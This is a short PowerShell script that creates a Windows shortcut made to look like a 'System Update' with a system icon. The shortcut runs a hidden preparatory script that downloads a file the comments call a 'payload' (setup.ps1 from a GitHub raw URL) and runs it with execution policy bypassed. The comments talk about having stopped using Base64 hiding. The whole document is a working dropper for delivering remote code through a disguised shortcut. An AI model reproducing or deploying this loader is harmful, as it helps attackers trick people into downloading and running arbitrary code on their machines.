# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" 
$LocalPs1Name = "setup.ps1"
$DestinationPath = "C:\ProgramData\$LocalPs1Name"

# ==========================================
# Key fix: Build plain text command, no longer use Base64 hiding
# ==========================================
# 1. Download the PS1 file first (use a simple command, don't put it in the shortcut)
# We write a small preparatory script to download the payload
$PrepScript = @"
`$ProgressPreference = 'SilentlyContinue'
Invoke-WebRequest -Uri '$Ps1Url' -OutFile '$DestinationPath' -UseBasicParsing
Start-Process powershell.exe -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File `"$DestinationPath`"' -WindowStyle Normal
"@

# Save this preparatory script locally (temporary file)
$PrepFile = "C:\ProgramData\run_setup.ps1"
Set-Content -Path $PrepFile -Value $PrepScript -Encoding UTF8

# ==========================================
# Create the .lnk file (point to the local preparatory script)
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "powershell.exe"
# Execute the local preparatory script directly, not the encoded command
$Shortcut.Arguments = "-NoProfile -ExecutionPolicy Bypass -File `"$PrepFile`""
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13" 
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 1 # Change to normal window style (1), so you can see the error

$Shortcut.Save()

Write-Host "Shortcut generated at: $ShortcutPath" -ForegroundColor Green